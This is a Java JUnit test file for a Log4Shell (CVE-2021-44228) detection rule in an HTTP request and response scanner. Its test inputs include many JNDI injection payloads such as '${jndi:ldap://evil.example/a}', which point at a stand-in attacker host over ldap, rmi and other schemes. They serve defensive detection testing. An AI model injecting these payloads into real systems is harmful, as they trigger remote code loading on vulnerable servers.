package com.intertraveler.respcheck;

import org.junit.jupiter.api.Test;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * {@code rules/log4j.yaml} 的规则测试：只针对 RC-JVM-LOG4J-JNDI 这一条规则。
 *
 * <p>引擎自身的行为（去重、排序、截断等）在 {@link RespCheckTest} 里验证。
 */
class Log4jRuleTest {

    private static final String RULE_ID = "RC-JVM-LOG4J-JNDI";

    /** 命中范围。 */

    @Test
    void matchesJndiLookupInResponseBody() {
        String response = "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                + "{\"msg\":\"${jndi:ldap://evil.example/a}\"}";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, RULE_ID);
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
        assertTrue(findings.get(0).getMatch().contains("jndi:ldap://evil.example/a"));
    }

    @Test
    void matchesJndiLookupInRequestBody() {
        String request = "POST /api/login HTTP/1.1\r\nHost: demo.local\r\nContent-Type: application/json\r\n\r\n"
                + "{\"user\":\"${jndi:rmi://evil.example/b}\"}";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, RULE_ID);
        assertEquals(1, findings.size());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesJndiLookupInRequestHeaders() {
        String request = "GET /x HTTP/1.1\r\nX-Trace: ${jndi:ldap://evil.example/a}\r\n\r\n";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, RULE_ID);
        assertEquals(1, findings.size());
        assertEquals("request.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesJndiLookupInResponseHeaders() {
        String response = "HTTP/1.1 200 OK\r\nX-Trace: ${jndi:ldap://evil.example/a}\r\n\r\n";

        ScanResult result = RespCheck.scan(null, response);

        List<Finding> findings = TestSupport.findingsOf(result, RULE_ID);
        assertEquals(1, findings.size());
        assertEquals("response.headers", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesEverySupportedScheme() {
        String[] schemes = {"ldap", "ldaps", "rmi", "dns", "iiop", "nis", "corba"};

        for (String scheme : schemes) {
            String response = "HTTP/1.1 200 OK\r\n\r\n${jndi:" + scheme + "://evil.example/x}";

            ScanResult result = RespCheck.scan(null, response);

            assertEquals(1, TestSupport.findingsOf(result, RULE_ID).size(), "should match scheme: " + scheme);
        }
    }

    @Test
    void doesNotMatchUnsupportedScheme() {
        String response = "HTTP/1.1 200 OK\r\n\r\n${jndi:http://evil.example/a}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, RULE_ID).isEmpty());
    }

    @Test
    void doesNotMatchJndiWithoutSchemeSeparator() {
        String response = "HTTP/1.1 200 OK\r\n\r\n${jndi:ldap:evil.example/a}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, RULE_ID).isEmpty());
    }

    @Test
    void doesNotMatchJndiWithoutPayload() {
        String response = "HTTP/1.1 200 OK\r\n\r\n${jndi:ldap://}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, RULE_ID).isEmpty());
    }

    /** 排除逻辑。 */

    @Test
    void excludeSuppressesMatchInTheSameSection() {
        String response = "HTTP/1.1 403 OK\r\n\r\nwaf blocked: ${jndi:ldap://evil.example/a}";

        ScanResult result = RespCheck.scan(null, response);

        assertTrue(TestSupport.findingsOf(result, RULE_ID).isEmpty(),
                "excludes should suppress the rule in this section");
    }

    @Test
    void excludeIsCaseInsensitiveAndCoversHoneypot() {
        String[] markers = {"WAF-Blocked", "waf_blocked", "honeypot blocked", "Honeypot_Blocked"};

        for (String marker : markers) {
            String response = "HTTP/1.1 403 OK\r\n\r\n" + marker + ": ${jndi:ldap://evil.example/a}";

            ScanResult result = RespCheck.scan(null, response);

            assertTrue(TestSupport.findingsOf(result, RULE_ID).isEmpty(), "should be excluded by: " + marker);
        }
    }

    @Test
    void excludeAppliesOnlyToTheSectionWhereItAppears() {
        String request = "POST /x HTTP/1.1\r\n\r\nwaf blocked ${jndi:rmi://evil.example/b}";
        String response = "HTTP/1.1 200 OK\r\n\r\n${jndi:ldap://evil.example/a}";

        ScanResult result = RespCheck.scan(request, response);

        List<Finding> findings = TestSupport.findingsOf(result, RULE_ID);
        assertEquals(1, findings.size());
        assertEquals("response.body", findings.get(0).getTargets().get(0));
    }

    /** 元数据。 */

    @Test
    void carriesCveAndCweTags() {
        ScanResult result = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\n${jndi:ldap://evil.example/a}");

        Finding finding = TestSupport.findingsOf(result, RULE_ID).get(0);

        assertTrue(finding.getTags().contains("cve:CVE-2021-44228"), finding.getTags().toString());
        assertTrue(finding.getTags().contains("cve:CVE-2021-45046"), finding.getTags().toString());
        assertTrue(finding.getTags().contains("cwe:CWE-917"), finding.getTags().toString());
    }

    @Test
    void descriptionIsPassedThrough() {
        ScanResult result = RespCheck.scan(null, "HTTP/1.1 200 OK\r\n\r\n${jndi:ldap://evil.example/a}");

        String description = TestSupport.findingsOf(result, RULE_ID).get(0).getDescription();

        assertNotNull(description);
        assertTrue(description.contains("JNDI"), description);
    }

    @Test
    void ruleDefinitionMatchesYaml() {
        Rule rule = TestSupport.loadRule(RULE_ID);

        assertNotNull(rule, "rule should be loaded from log4j.yaml");
        assertEquals(Rule.Severity.CRITICAL, rule.getSeverity());
        assertEquals("injection", rule.getCategory());
        assertEquals(1, rule.getPatterns().size());
        assertEquals(1, rule.getExcludes().size());
        assertEquals(4, rule.getTargets().size());
        assertTrue(rule.getTargets().contains("request.headers"));
        assertTrue(rule.getTargets().contains("request.body"));
        assertTrue(rule.getTargets().contains("response.headers"));
        assertTrue(rule.getTargets().contains("response.body"));
        assertFalse(rule.getDescription().isEmpty());
        assertNotNull(rule.getTags());
    }
}
